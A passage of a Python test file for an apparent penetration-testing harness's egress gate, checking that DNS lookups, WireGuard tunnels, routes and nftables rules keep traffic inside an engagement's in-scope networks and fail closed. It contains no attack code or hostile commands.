def test_wireguard_profile_names_resolvers_without_using_them():
    from turboharness.egress import WireGuardProfile

    profile = WireGuardProfile(WG_PROFILE.replace("DNS = 10.2.10.254", "DNS = 10.2.10.254, corp.example, fd00::53, 10.2.10.254"))
    assert profile.problem == "" and profile.dns == ["10.2.10.254", "fd00::53"]  # a search domain is not a resolver
    assert "DNS" in profile.removed and "DNS" not in profile.render("192.0.2.10", 51820)  # never part of what wg is given
    assert WireGuardProfile(WG_PROFILE.replace("DNS", "#DNS")).dns == []
    # under [Peer] it is not the resolver line
    assert WireGuardProfile(WG_PROFILE.replace("DNS = 10.2.10.254\n", "") + "DNS = 10.9.9.9\n").dns == []


DOCKER_RESOLV = "# Generated by Docker Engine.\nnameserver 127.0.0.11\noptions ndots:0\n"


def test_resolver_file_is_held_in_place_and_put_back(tmp_path):
    import os

    from turboharness.egress import RESOLV_MARK, Resolver

    path, keep = tmp_path / "resolv.conf", tmp_path / "run" / "resolv.conf.before"
    path.write_bytes(DOCKER_RESOLV.encode())
    inode = os.stat(path).st_ino
    resolver = Resolver(path, keep)
    assert not resolver.held() and resolver.release() == "" and path.read_bytes() == DOCKER_RESOLV.encode()

    assert resolver.hold(["10.2.10.254", "10.2.10.10"], "wg0") == ""
    text = path.read_bytes().decode()
    assert text.startswith(RESOLV_MARK) and resolver.held() and b"\r" not in path.read_bytes()
    assert [line for line in text.splitlines() if line.startswith("nameserver")] == ["nameserver 10.2.10.254", "nameserver 10.2.10.10"]
    assert "127.0.0.11" not in text and "wg0" in text.splitlines()[0]
    assert os.stat(path).st_ino == inode  # written in place: in a container the file is a mount, and cannot be replaced
    assert keep.read_bytes() == DOCKER_RESOLV.encode() and resolver.servers_before() == ["127.0.0.11"]

    # the resolvers cannot be asked (the tunnel is down): no resolver at all, never the one from before
    assert resolver.hold([], "") == ""
    closed = path.read_text(encoding="utf-8")
    assert closed.startswith(RESOLV_MARK) and "nameserver" not in closed and keep.read_bytes() == DOCKER_RESOLV.encode()

    # a gate that starts again over its own file still knows what to put back
    again = Resolver(path, keep)
    assert again.held() and again.servers_before() == ["127.0.0.11"]
    assert again.hold(["10.2.10.254"], "wg0") == "" and keep.read_bytes() == DOCKER_RESOLV.encode()
    assert again.release() == "" and path.read_bytes() == DOCKER_RESOLV.encode() and not keep.exists()
    assert os.stat(path).st_ino == inode and not again.held()

    # somebody rewrote the file while the gate held it (Docker does, when a network is attached):
    # theirs is what goes back from then on
    assert resolver.hold(["10.2.10.254"], "wg0") == ""
    path.write_bytes(b"nameserver 192.168.65.7\nnameserver fe80::1%eth0\nsearch lan\n")
    assert not resolver.held()
    assert resolver.hold(["10.2.10.254"], "wg0") == "" and resolver.held()
    assert resolver.servers_before() == ["192.168.65.7", "fe80::1"]
    assert resolver.release() == "" and path.read_bytes() == b"nameserver 192.168.65.7\nnameserver fe80::1%eth0\nsearch lan\n"

    # what the file held is lost (the gate's file, nothing kept): it stays shut and says so
    assert resolver.hold(["10.2.10.254"], "wg0") == ""
    keep.unlink()
    lost = Resolver(path, keep)
    assert "not known" in lost.release() and lost.held() and "nameserver" not in path.read_text(encoding="utf-8")
    with pytest.raises(OSError, match="no resolver is known"):
        lost.lookup("vpn.example.net")

    # a file that cannot be read or written is a problem said, not an exception
    assert "cannot read" in Resolver(tmp_path / "missing" / "resolv.conf", keep).hold(["10.2.10.254"], "wg0")
    assert Resolver(tmp_path / "missing" / "resolv.conf", keep).release() == ""


def _dns_reply(question: bytes, *addresses: str, flags: int = 0x8180, alias: bool = False, ident: bytes | None = None) -> bytes:
    """A resolver's answer to `question`: an optional CNAME, then one A record per address."""
    import ipaddress
    import struct

    records = b""
    if alias:
        records += b"\xc0\x0c" + struct.pack("!HHIH", 5, 1, 60, 4) + b"\x01x\xc0\x0c"
    for address in addresses:
        records += b"\xc0\x0c" + struct.pack("!HHIH", 1, 1, 60, 4) + ipaddress.IPv4Address(address).packed
    count = len(addresses) + int(alias)
    return (ident or question[:2]) + struct.pack("!HHHHH", flags, 1, count, 0, 0) + question[12:] + records


def test_the_gate_asks_for_the_first_vpn_itself(monkeypatch):
    from turboharness import egress

    question = egress._dns_question("vpn.example.net.", 0x1234)
    assert question[:2] == b"\x12\x34" and question[2:4] == b"\x01\x00"  # one question, recursion wanted
    assert question[12:] == b"\x03vpn\x07example\x03net\x00\x00\x01\x00\x01"
    for bad in ("", "a..b", "x" * 64 + ".example", "caf\xe9.example", ".".join(["a" * 60] * 5)):
        with pytest.raises(OSError, match="not a name"):
            egress._dns_question(bad, 1)

    assert egress._dns_answer(_dns_reply(question, "192.0.2.11", "192.0.2.10", alias=True), 0x1234) == (["192.0.2.11", "192.0.2.10"], False)
    assert egress._dns_answer(_dns_reply(question, flags=0x8380), 0x1234) == ([], True)  # cut short
    for reply, why in (
        (_dns_reply(question, "192.0.2.10", ident=b"\x00\x01"), "not an answer"),  # someone else's question
        (_dns_reply(question, "192.0.2.10", flags=0x0100), "not an answer"),  # a question, not a reply
        (_dns_reply(question, flags=0x8183), "error code 3"),  # no such name
        (_dns_reply(question, "192.0.2.10")[:-3], "cannot be read"),
        (b"\x12\x34", "cannot be read"),
        (question[:2] + b"\x81\x80\x00\x01\x00\x09\x00\x00\x00\x00" + question[12:], "cannot be read"),  # nine answers promised
    ):
        with pytest.raises(OSError, match=why):
            egress._dns_answer(reply, 0x1234)

    asked: list[tuple[str, bool]] = []
    script: dict = {}

    def exchange(server, packet, timeout, tcp):
        asked.append((server, tcp))
        result = script[(server, tcp)]
        if isinstance(result, Exception):
            raise result
        return result(packet)

    monkeypatch.setattr(egress, "_dns_exchange", exchange)
    # the first resolver is silent, the second answers in one datagram
    script.update({("127.0.0.11", False): TimeoutError("timed out"),
                   ("192.168.65.7", False): lambda q: _dns_reply(q, "192.0.2.11", "192.0.2.10", "192.0.2.10")})
    assert egress.ask_resolvers("vpn.example.net", ["127.0.0.11", "192.168.65.7"]) == ["192.0.2.10", "192.0.2.11"]
    assert asked == [("127.0.0.11", False), ("192.168.65.7", False)]
    # an answer too long for a datagram is asked for again over TCP, of the same resolver
    del asked[:]
    script.update({("127.0.0.11", False): lambda q: _dns_reply(q, flags=0x8380),
                   ("127.0.0.11", True): lambda q: _dns_reply(q, "192.0.2.12")})
    assert egress.ask_resolvers("vpn.example.net", ["127.0.0.11"]) == ["192.0.2.12"] and asked == [("127.0.0.11", False), ("127.0.0.11", True)]
    # no address, an error, nobody to ask: the reason, as an OSError resolve_remotes turns into the hop's problem
    script[("127.0.0.11", False)] = lambda q: _dns_reply(q)
    with pytest.raises(OSError, match="knows no address"):
        egress.ask_resolvers("vpn.example.net", ["127.0.0.11"])
    script[("127.0.0.11", False)] = lambda q: _dns_reply(q, flags=0x8183)
    remotes, problem = egress.resolve_remotes(
        [("vpn.example.net", 443, "udp")], may_look_up=True, lookup=lambda name: egress.ask_resolvers(name, ["127.0.0.11"])
    )
    assert remotes == [] and problem == "cannot resolve vpn.example.net: the resolver answered with error code 3"
    with pytest.raises(OSError, match="no resolver is known"):
        egress.ask_resolvers("vpn.example.net", [])


class Kernel:
    """Enough of `ip`, `wg` and `nft` for the gate to run against: links, addresses, routes (with
    metrics, and gone with their device), WireGuard handshakes, and the one table."""

    def __init__(self):
        self.calls: list[str] = []
        self.links: dict[str, dict] = {}
        self.routes: list[dict] = []
        self.handshakes: dict[str, int] = {}  # adapter -> seconds since its peer answered
        self.conf: dict[str, str] = {}
        self.table = ""
        self.loads = 0
        self.fail: str | None = None
        self.link("lo", "127.0.0.1/8")
        self.link("eth0", "10.213.250.3/29")  # the control network
        self.link("eth1", "172.20.0.5/24")  # the plain network
        self.routes.append({"dst": "default", "gateway": "172.20.0.1", "dev": "eth1"})

    def link(self, name: str, *addresses: str, mtu: int = 1500) -> None:
        self.links[name] = {"up": True, "addresses": [], "mtu": mtu}
        for address in addresses:
            self._address(name, address)

    def _address(self, name: str, address: str) -> None:
        import ipaddress

        self.links[name]["addresses"].append(address)
        net = ipaddress.ip_interface(address).network
        if net.prefixlen < net.max_prefixlen and name != "lo":
            self.routes.append({"dst": str(net), "dev": name, "protocol": "kernel", "scope": "link"})

    def unlink(self, name: str) -> None:
        """The device is gone, and its routes with it."""
        self.links.pop(name, None)
        self.routes = [route for route in self.routes if route["dev"] != name]

    def _family(self, six: bool) -> list[dict]:
        return [route for route in self.routes if (":" in route["dst"]) == six]

    def _path(self, address: str) -> list[dict]:
        import ipaddress

        ip = ipaddress.ip_address(address)
        best = None
        for route in self._family(ip.version == 6):
            net = ipaddress.ip_network("0.0.0.0/0" if route["dst"] == "default" else route["dst"])
            if ip in net:
                rank = (net.prefixlen, -int(route.get("metric", 0)))
                if best is None or rank > best[0]:
                    best = (rank, route)
        return [{"dst": address, **{k: v for k, v in best[1].items() if k in ("dev", "gateway")}}] if best else []

    def said(self, start: str) -> list[str]:
        return [call for call in self.calls if call.startswith(start)]

    def __call__(self, *argv: str, stdin: str | None = None) -> tuple[int, str, str]:
        import json
        import time
        from pathlib import Path

        line = " ".join(argv)
        self.calls.append(line)
        if self.fail and self.fail in line:
            return 1, "", "refused"
        match argv:
            case ("ip", "-s", "-j", "addr"):
                return 0, json.dumps([{
                    "ifname": name, "flags": ["UP", "LOWER_UP"] if link["up"] else ["POINTOPOINT"],
                    "operstate": "UNKNOWN" if link["up"] else "DOWN",
                    "addr_info": [{"family": "inet6" if ":" in a else "inet", "local": a.split("/")[0],
                                   "prefixlen": int(a.split("/")[1]), "scope": "global"} for a in link["addresses"]],
                } for name, link in self.links.items()]), ""
            case ("ip", "-j", "route", "show"):
                return 0, json.dumps(self._family(False)), ""
            case ("ip", "-j", "-6", "route", "show"):
                return 0, json.dumps(self._family(True)), ""
            case ("ip", "-j", "route", "get", address):
                found = self._path(address)
                return (0, json.dumps(found), "") if found else (2, "", "RTNETLINK answers: Network is unreachable")
            case ("ip", "-j", "link", "show", "dev", name):
                return (0, json.dumps([{"ifname": name, "mtu": self.links[name]["mtu"]}]), "") if name in self.links else (1, "", "")
            case ("ip", "link", "add", name, "type", "wireguard"):
                self.links[name] = {"up": False, "addresses": [], "mtu": 1420}
            case ("ip", "link", "del", name):
                if name not in self.links:
                    return 1, "", "Cannot find device"
                self.unlink(name)
            case ("ip", "link", "set", name, "mtu", mtu):
                self.links[name]["mtu"] = int(mtu)
            case ("ip", "link", "set", name, "up"):
                self.links[name]["up"] = True
            case ("ip", "addr", "add", address, "dev", name):
                self._address(name, address)
            case ("ip", "route", "replace", dst, *rest):
                route = {"dst": dst, "dev": rest[rest.index("dev") + 1]}
                if "via" in rest:
                    route["gateway"] = rest[rest.index("via") + 1]
                if "metric" in rest:
                    route["metric"] = int(rest[rest.index("metric") + 1])
                if route["dev"] not in self.links:
                    return 2, "", "Cannot find device"
                # replace matches the network and the metric: a route of another weight stays
                self.routes = [r for r in self.routes if (r["dst"], r.get("metric", 0)) != (dst, route.get("metric", 0))]
                self.routes.append(route)
            case ("ip", "route", "del", dst):
                matching = sorted((r for r in self.routes if r["dst"] == dst), key=lambda r: r.get("metric", 0))
                if not matching:
                    return 2, "", "RTNETLINK answers: No such process"
                self.routes.remove(matching[0])
            case ("wg", "setconf", name, path):
                self.conf[name] = Path(path).read_text(encoding="utf-8")
            case ("wg", "show", name, "latest-handshakes"):
                if name not in self.links:
                    return 1, "", "No such device"
                ago = self.handshakes.get(name)
                return 0, f"{_wg_key(2)}\t{int(time.time()) - ago if ago is not None else 0}\n", ""
            case ("nft", "list", "table", "inet", _):
                return (0, self.table, "") if self.table else (1, "", "No such file or directory")
            case ("nft", "-f", "-"):
                self.table, self.loads = stdin or "", self.loads + 1
            case ("nft", "-j", "list", "counter", *_):
                return 0, "{}", ""
        return 0, "", ""


class NoPivots:
    """The gate with no pivot in play."""

    stubborn: list = []

    class cert:
        fingerprint = ""

    def reconcile(self, *args):
        return False

    def rule_specs(self):
        return ()

    def views(self, interfaces=None):
        return []

    def stop_all(self):
        return {}

    def close(self):
        pass


def _gate(tmp_path, monkeypatch, kernel, scope: str, profiles: dict | None = None):
    """A gate over `kernel`, an engagement folder holding `scope` and the VPN profiles, and a
    resolver file as Docker writes it. Returns (gate, engagement folder, resolver file)."""
    from turboharness import egress
    from turboharness.settings import Settings

    engagement = tmp_path / "engagement"
    (engagement / "vpn").mkdir(parents=True)
    (engagement / "scope.yaml").write_text(scope, encoding="utf-8")
    for name, text in (profiles or {}).items():
        (engagement / "vpn" / name).write_text(text, encoding="utf-8")
    resolv = tmp_path / "resolv.conf"
    resolv.write_bytes(DOCKER_RESOLV.encode())
    monkeypatch.setattr(egress, "_run", kernel)
    gate = egress.Gate(
        Settings(engagement_dir=engagement, data_dir=tmp_path / "data", control_net="10.213.250.0/29"),
        run_dir=tmp_path / "run", resolv_conf=resolv,
    )
    gate.pivots = NoPivots()
    return gate, engagement, resolv


def _rules(kernel) -> list[str]:
    return [line.strip() for line in kernel.table.splitlines()]


def _servers(resolv) -> list[str]:
    return [line.split()[1] for line in resolv.read_text(encoding="utf-8").splitlines() if line.startswith("nameserver")]


TUN_SCOPE = """engagement: client-x
egress:
  adapter: tun0
  dns: [10.8.0.53, 172.16.40.53, 8.8.8.8]
in_scope:
  cidrs: [10.8.0.0/24, 172.16.0.0/16]
"""


def _client_vpn(kernel) -> None:
    """The client's VPN as another program brought it up: one in-scope range is not behind it."""
    kernel.link("tun0", "10.8.0.6/24")
    kernel.routes += [
        {"dst": "172.16.0.0/16", "gateway": "10.8.0.1", "dev": "tun0"},
        {"dst": "172.16.40.0/24", "gateway": "172.20.0.1", "dev": "eth1"},
    ]


def test_names_are_asked_through_the_adapter_or_not_at_all(tmp_path, monkeypatch):
    from turboharness.egress import RESOLV_MARK

    kernel = Kernel()
    _client_vpn(kernel)
    gate, engagement, resolv = _gate(tmp_path, monkeypatch, kernel, TUN_SCOPE)

    state = gate.refresh()
    assert state["locked"] and state["problem"] == "" and state["interface"] == "tun0"
    # asked: the resolver that is in scope AND behind the adapter. The other two are named with the reason.
    assert state["dns"] == {
        "servers": ["10.8.0.53"], "applied": True, "source": "scope.yaml (egress.dns)", "problem": "",
        "left_out": [
            "8.8.8.8: not in scope (in_scope), so no name is sent to it",
            "172.16.40.53: routed through eth1 (172.16.40.0/24), not tun0",
        ],
    }
    assert _servers(resolv) == ["10.8.0.53"] and resolv.read_text(encoding="utf-8").startswith(RESOLV_MARK)
    assert "127.0.0.11" not in resolv.read_text(encoding="utf-8")  # no host resolver to fall back to
    rules = _rules(kernel)
    others = "meta skuid != { 65533, 65534 }"
    for proto in ("udp", "tcp"):
        assert f'oifname "tun0" {others} ip daddr != {{ 10.8.0.0/24, 172.16.0.0/16 }} {proto} dport 53 counter name blocked drop' in rules
        assert f'oifname "tun0" {others} meta nfproto ipv6 {proto} dport 53 counter name blocked drop' in rules
    closed = 'oifname "lo" ip daddr 127.0.0.11 counter name blocked drop'
    assert rules.index(closed) < rules.index('oifname "lo" accept') and rules.index(f'oifname "tun0" {others} meta nfproto ipv6 tcp dport 53 counter name blocked drop') < rules.index('oifname "tun0" accept')
    generation = state["generation"]
    assert gate.refresh()["generation"] == generation and kernel.loads == 1  # nothing changed: nothing reloaded

    # the VPN drops: no resolver is listed, least of all the host's; the rules keep port 53 shut
    kernel.links["tun0"]["up"] = False
    state = gate.refresh()
    assert state["problem"] == "selected adapter tun0 is down" and state["generation"] > generation
    assert state["dns"]["servers"] == [] and not state["dns"]["applied"]
    assert state["dns"]["problem"] == "the egress adapter is not up, so no name is looked up"
    text = resolv.read_text(encoding="utf-8")
    assert text.startswith(RESOLV_MARK) and "nameserver" not in text
    rules = _rules(kernel)
    assert 'oifname "lo" udp dport 53 counter name blocked drop' in rules and 'oifname "lo" tcp dport 53 counter name blocked drop' in rules
    assert not any(line.startswith('oifname "tun0"') for line in rules)

    # back up: asked again
    kernel.links["tun0"]["up"] = True
    assert gate.refresh()["dns"]["applied"] and _servers(resolv) == ["10.8.0.53"]

    # the route to the resolver moves off the adapter: it is not asked any more
    kernel.routes.append({"dst": "10.8.0.53/32", "gateway": "172.20.0.1", "dev": "eth1"})
    state = gate.refresh()
    assert state["problem"] == "" and state["dns"]["problem"] == "no resolver is routed through tun0"
    assert _servers(resolv) == [] and closed not in _rules(kernel)
    kernel.routes.pop()
    assert gate.refresh()["dns"]["applied"]

    # the engagement file cannot be read: nothing leaves, and the file the gate holds stays shut
    good = (engagement / "scope.yaml").read_text(encoding="utf-8")
    (engagement / "scope.yaml").write_text("egress: [not, a, mapping", encoding="utf-8")
    state = gate.refresh()
    assert "scope file unreadable" in state["problem"] and "no name is looked up" in state["dns"]["problem"]
    assert _servers(resolv) == [] and resolv.read_text(encoding="utf-8").startswith(RESOLV_MARK)
    assert 'oifname "lo" udp dport 53 counter name blocked drop' in _rules(kernel)
    (engagement / "scope.yaml").write_text(good, encoding="utf-8")
    assert gate.refresh()["dns"]["applied"] and _servers(resolv) == ["10.8.0.53"]

    # the rules cannot be loaded: no rules, no VPNs, no resolver
    kernel.fail = "nft -f"
    (engagement / "scope.yaml").write_text(good.replace("172.16.0.0/16]", "172.16.0.0/16, 10.9.0.0/24]"), encoding="utf-8")  # a change to load
    state = gate.refresh()
    assert not state["locked"] and "could not install the firewall rules" in state["problem"] and _servers(resolv) == []
    kernel.fail = None
    assert gate.refresh()["dns"]["servers"] == ["10.8.0.53"]

    # teardown 1: the engagement stops naming resolvers. The file is the one Docker wrote, byte for byte.
    (engagement / "scope.yaml").write_text(good.replace("  dns: [10.8.0.53, 172.16.40.53, 8.8.8.8]\n", ""), encoding="utf-8")
    state = gate.refresh()
    assert state["dns"] == {"servers": [], "applied": False, "source": "", "problem": "", "left_out": []}
    assert resolv.read_bytes() == DOCKER_RESOLV.encode() and not (tmp_path / "run" / "resolv.conf.before").exists()
    assert "dport 53" not in kernel.table and "127.0.0.11" not in kernel.table
    assert kernel.table == ruleset("tun0", "10.213.250.0/29")  # and the rules are the ones from before the feature

    # teardown 2: the gate ends while it holds the file
    (engagement / "scope.yaml").write_text(good, encoding="utf-8")
    assert gate.refresh()["dns"]["applied"] and _servers(resolv) == ["10.8.0.53"]
    gate.close()
    assert resolv.read_bytes() == DOCKER_RESOLV.encode()


def test_unreadable_scope_on_first_refresh_protects_dns_until_valid_policy(tmp_path, monkeypatch):
    kernel = Kernel()
    _client_vpn(kernel)
    gate, engagement, resolv = _gate(tmp_path, monkeypatch, kernel, "egress: [")
    state = gate.refresh()
    assert "scope file unreadable" in state["problem"] and state["dns"]["problem"]
    assert _servers(resolv) == []
    rules = _rules(kernel)
    block = 'oifname "lo" meta skgid != 0 ip daddr 127.0.0.11 counter name blocked drop'
    assert rules.index(block) < rules.index('oifname "lo" accept')
    (engagement / "scope.yaml").write_text("engagement: restored\n", encoding="utf-8")
    assert not gate.refresh()["dns"]["problem"]
    assert resolv.read_bytes() == DOCKER_RESOLV.encode()
    assert block not in _rules(kernel)


@pytest.mark.parametrize("case", ["missing_file", "lost_history", "active", "release_failed"])
def test_dns_restrictions_survive_incomplete_resolver_state(tmp_path, monkeypatch, case):
    from turboharness.egress import Gate

    kernel = Kernel()
    _client_vpn(kernel)
    first, engagement, resolv = _gate(tmp_path, monkeypatch, kernel, TUN_SCOPE)
    assert first.refresh()["dns"]["applied"]
    # Restart with a fresh runtime directory and no copy of the original resolver.
    gate = Gate(first.settings, run_dir=tmp_path / "restart", resolv_conf=resolv)
    gate.pivots = NoPivots()
    if case == "missing_file":
        resolv.unlink()
    if case == "release_failed":
        (engagement / "scope.yaml").write_text("engagement: restored\n", encoding="utf-8")
    if case == "lost_history":
        kernel.links["tun0"]["up"] = False
    state = gate.refresh()
    assert state["dns"]["applied"] == (case == "active")
    if case != "active":
        assert state["dns"]["problem"]
    rules = _rules(kernel)
    group = "" if case == "active" else "meta skgid != 0 "
    block = f'oifname "lo" {group}ip daddr 127.0.0.11 counter name blocked drop'
    assert rules.index(block) < rules.index('oifname "lo" accept')


def test_missing_resolver_during_release_keeps_backup_for_retry(tmp_path, monkeypatch):
    kernel = Kernel()
    _client_vpn(kernel)
    gate, engagement, resolv = _gate(tmp_path, monkeypatch, kernel, TUN_SCOPE)
    assert gate.refresh()["dns"]["applied"]
    held = resolv.read_bytes()
    resolv.unlink()
    (engagement / "scope.yaml").write_text("engagement: restored\n", encoding="utf-8")
    assert "cannot read" in gate.refresh()["dns"]["problem"]
    assert gate.resolver.keep.read_bytes() == DOCKER_RESOLV.encode()
    block = 'oifname "lo" meta skgid != 0 ip daddr 127.0.0.11 counter name blocked drop'
    assert block in _rules(kernel)
    resolv.write_bytes(held)
    assert not gate.refresh()["dns"]["problem"]
    assert resolv.read_bytes() == DOCKER_RESOLV.encode()
    assert block not in _rules(kernel)


def test_an_engagement_that_names_no_resolver_changes_nothing(tmp_path, monkeypatch):
    kernel = Kernel()
    _client_vpn(kernel)
    gate, _, resolv = _gate(tmp_path, monkeypatch, kernel, TUN_SCOPE.replace("  dns: [10.8.0.53, 172.16.40.53, 8.8.8.8]\n", ""))
    state = gate.refresh()
    assert state["problem"] == "" and state["dns"]["servers"] == [] and state["dns"]["problem"] == ""
    assert resolv.read_bytes() == DOCKER_RESOLV.encode() and kernel.table == ruleset("tun0", "10.213.250.0/29")
    assert not kernel.said("ip -j route show")  # and the routing table is not even read for it
    gate.close()
    assert resolv.read_bytes() == DOCKER_RESOLV.encode()

    # a gate that died holding the file, and starts for an engagement that names no resolver: put back
    held = Kernel()
    _client_vpn(held)
    first, engagement, resolv = _gate(tmp_path / "again", monkeypatch, held, TUN_SCOPE)
    assert first.refresh()["dns"]["applied"] and _servers(resolv) == ["10.8.0.53"]
    from turboharness import egress

    (engagement / "scope.yaml").write_text(TUN_SCOPE.replace("  dns: [10.8.0.53, 172.16.40.53, 8.8.8.8]\n", ""), encoding="utf-8")
    second = egress.Gate(first.settings, run_dir=tmp_path / "again" / "run", resolv_conf=resolv)
    second.pivots = NoPivots()
    assert second.refresh()["dns"]["problem"] == "" and resolv.read_bytes() == DOCKER_RESOLV.encode()


def _wg_profile(address: str, endpoint: str, allowed: str, private: int = 1, extra: str = "") -> str:
    return (f"[Interface]\nPrivateKey = {_wg_key(private)}\nAddress = {address}\n{extra}"
            f"[Peer]\nPublicKey = {_wg_key(2)}\nEndpoint = {endpoint}\nAllowedIPs = {allowed}\n")


LUDUS_SCOPE = """engagement: goad
egress:
  chain:
    - { name: ludus, type: wireguard, config: vpn/ludus.conf, adapter: wg0 }
  dns: profile
in_scope:
  cidrs: [10.2.10.0/24]
"""


def test_resolvers_from_the_wireguard_profile_only_when_the_engagement_says_so(tmp_path, monkeypatch):
    kernel = Kernel()
    profile = _wg_profile("198.51.100.2/32", "192.0.2.10:51820", "10.2.0.0/16", extra="DNS = 10.2.10.254, 1.1.1.1, lab.example\n")
    gate, engagement, resolv = _gate(tmp_path, monkeypatch, kernel, LUDUS_SCOPE, {"ludus.conf": profile})

    state = gate.refresh()  # the device is made; its peer has not answered yet
    assert state["problem"] == "VPN 'ludus': connecting" and not state["dns"]["applied"]
    assert _servers(resolv) == [] and resolv.read_bytes() != DOCKER_RESOLV.encode()  # shut before the tunnel is up
    kernel.handshakes["wg0"] = 5
    state = gate.refresh()
    assert state["problem"] == "" and state["interface"] == "wg0"
    assert state["dns"]["servers"] == ["10.2.10.254"] and state["dns"]["source"] == "the profile of 'ludus' (DNS =)"
    assert state["dns"]["left_out"] == ["1.1.1.1: not in scope (in_scope), so no name is sent to it"]  # the profile is not trusted
    assert _servers(resolv) == ["10.2.10.254"] and "wg0" in resolv.read_text(encoding="utf-8").splitlines()[0]
    assert state["chain"][0]["removed_from_profile"] == []  # the DNS line was asked for, so it is not "left out"
    assert 'oifname "wg0" meta skuid != { 65533, 65534 } ip daddr != 10.2.10.0/24 udp dport 53 counter name blocked drop' in _rules(kernel)

    # a profile whose resolver is outside the scope: none is asked, and the file names none
    (engagement / "vpn" / "ludus.conf").write_text(profile.replace("10.2.10.254, ", ""), encoding="utf-8")
    import os

    os.utime(engagement / "vpn" / "ludus.conf", ns=(1, 1))  # a changed profile is a new tunnel
    kernel.handshakes.pop("wg0")
    gate.refresh()
    kernel.handshakes["wg0"] = 5
    state = gate.refresh()
    assert state["problem"] == "" and state["dns"]["problem"] == "no resolver may be asked" and _servers(resolv) == []
    gate.close()
    assert resolv.read_bytes() == DOCKER_RESOLV.encode()

    # the same profile, an engagement that does not ask: DNS is left out and reported, as before
    quiet = Kernel()
    quiet.handshakes["wg0"] = 5
    gate, _, resolv = _gate(tmp_path / "quiet", monkeypatch, quiet, LUDUS_SCOPE.replace("  dns: profile\n", ""), {"ludus.conf": profile})
    gate.refresh()
    state = gate.refresh()
    assert state["problem"] == "" and state["chain"][0]["removed_from_profile"] == ["DNS"]
    assert resolv.read_bytes() == DOCKER_RESOLV.encode() and "dport 53" not in quiet.table


def test_the_first_vpn_is_found_without_the_resolver_file_the_gate_holds(tmp_path, monkeypatch):
    """The file names the engagement's resolvers (or none) while the gate holds it. The address of
    the first VPN is the one name the gate itself needs, and it must come from neither."""
    import socket

    from turboharness import egress

    kernel = Kernel()
    scope = LUDUS_SCOPE.replace("dns: profile", "dns: 10.2.10.254")
    profile = _wg_profile("198.51.100.2/32", "ludus.example.net:51820", "10.2.0.0/16")
    gate, _, resolv = _gate(tmp_path, monkeypatch, kernel, scope, {"ludus.conf": profile})
    through_the_file: list[str] = []
    by_the_gate: list[str] = []

    def getaddrinfo(host, *args, **kwargs):
        through_the_file.append(host)
        return [(socket.AF_INET, socket.SOCK_DGRAM, 17, "", ("192.0.2.10", 0))]

    def exchange(server, question, timeout, tcp):
        by_the_gate.append(server)
        return _dns_reply(question, "192.0.2.77")

    monkeypatch.setattr(egress.socket, "getaddrinfo", getaddrinfo)
    monkeypatch.setattr(egress, "_dns_exchange", exchange)

    state = gate.refresh()  # the file is still Docker's when the name is first needed
    assert through_the_file == ["ludus.example.net"] and state["chain"][0]["remotes"] == ["192.0.2.10:51820/udp"]
    kernel.handshakes["wg0"] = 5
    assert gate.refresh()["dns"]["applied"] and 'oifname "lo" ip daddr 127.0.0.11 counter name blocked drop' in _rules(kernel)

    # the device is lost while the engagement's resolvers are in use: the rules shut the ones from
    # before, so this round's question is not sent at all ...
    kernel.unlink("wg0")
    state = gate.refresh()
    assert state["chain"][0]["state"] == "failed" and "closed while the engagement's are in use" in state["chain"][0]["problem"]
    assert through_the_file == ["ludus.example.net"] and by_the_gate == [] and _servers(resolv) == []
    assert 'oifname "lo" ip daddr 127.0.0.11 counter name blocked drop' not in _rules(kernel)
    assert 'oifname "lo" meta skgid != 0 ip daddr 127.0.0.11 counter name blocked drop' in _rules(kernel)  # open for gate (gid 0) alone, shut for runner
    # the next round asks them, by address and not through the file
    state = gate.refresh()
    assert by_the_gate == ["127.0.0.11"] and through_the_file == ["ludus.example.net"]
    assert state["chain"][0]["remotes"] == ["192.0.2.77:51820/udp"] and state["chain"][0]["problem"] == ""
    assert "ip daddr 192.0.2.77 udp dport 51820 accept" in kernel.table and _servers(resolv) == []


# -- chains of WireGuard hops --------------------------------------------------


def test_routes_under_another_hops_routes_decide_nothing():
    """The hops of a chain leave their routes under the last hop's, heavier: the kernel uses the
    lightest, and so does the check, whatever order the table is listed in."""
    table = [
        {"dst": "0.0.0.0/1", "dev": "wg0", "metric": 10},
        {"dst": "0.0.0.0/1", "dev": "wg1"},
        {"dst": "10.2.0.0/16", "dev": "wg1", "metric": 5},
        {"dst": "10.2.0.0/16", "dev": "wg0", "metric": 20},
        {"dst": "default", "gateway": "172.20.0.1", "dev": "eth1"},
    ]
    for routes in (table, table[::-1]):
        assert route_problems(["10.2.10.5", "10.2.0.0/16", "100.64.0.0/10"], routes, "wg1") == []
        assert route_problems(["10.2.10.5"], routes, "wg0") == ["10.2.10.5: routed through wg1 (10.2.0.0/16), not wg0"]
    # the last hop gone: what is left sends the target into a tunnel that is not the adapter, and that is said
    left = [route for route in table if route["dev"] != "wg1"]
    assert route_problems(["10.2.10.5"], left, "wg1") == ["10.2.10.5: routed through wg0 (10.2.0.0/16), not wg1"]
    # a hole in a range is still a hole when the hole's own spare points the right way
    holed = table + [{"dst": "10.2.40.0/24", "dev": "eth1"}, {"dst": "10.2.40.0/24", "dev": "wg1", "metric": 50}]
    assert route_problems(["10.2.0.0/16"], holed, "wg1") == ["10.2.0.0/16: part of it (10.2.40.0/24) is routed through eth1, not wg1"]


CHAIN_SCOPE = """engagement: client-x
egress:
  chain:
    - { name: work, type: wireguard, config: vpn/work.conf, adapter: wg0 }
    - { name: client, type: wireguard, config: vpn/client.conf, adapter: wg1 }
in_scope:
  cidrs: [10.2.10.0/24]
"""
WORK = _wg_profile("10.100.0.2/32", "192.0.2.10:51820", "0.0.0.0/0")
CLIENT = _wg_profile("10.2.99.2/32", "10.100.0.1:51821", "0.0.0.0/0", private=3)


def test_two_wireguard_hops_each_dialled_through_the_one_before(tmp_path, monkeypatch):
    import os

    kernel = Kernel()
    gate, engagement, _ = _gate(tmp_path, monkeypatch, kernel, CHAIN_SCOPE, {"work.conf": WORK, "client.conf": CLIENT})
    plain = 'oifname != { "wg0", "wg1" } ip daddr 192.0.2.10 udp dport 51820 accept'
    inner = 'oifname "wg0" ip daddr 10.100.0.1 udp dport 51821 accept'

    state = gate.refresh()
    assert state["locked"] and state["problem"] == "VPN 'work': connecting"
    assert [hop["state"] for hop in state["chain"]] == ["connecting", "waiting for the hop before it"]
    # the first hop: its endpoint stays on the plain network, and its routes weigh more than the last hop's will
    for call in ("ip route replace 192.0.2.10/32 via 172.20.0.1 dev eth1", "ip route replace 0.0.0.0/1 dev wg0 metric 10",
                 "ip route replace 128.0.0.0/1 dev wg0 metric 10"):
        assert call in kernel.calls, call
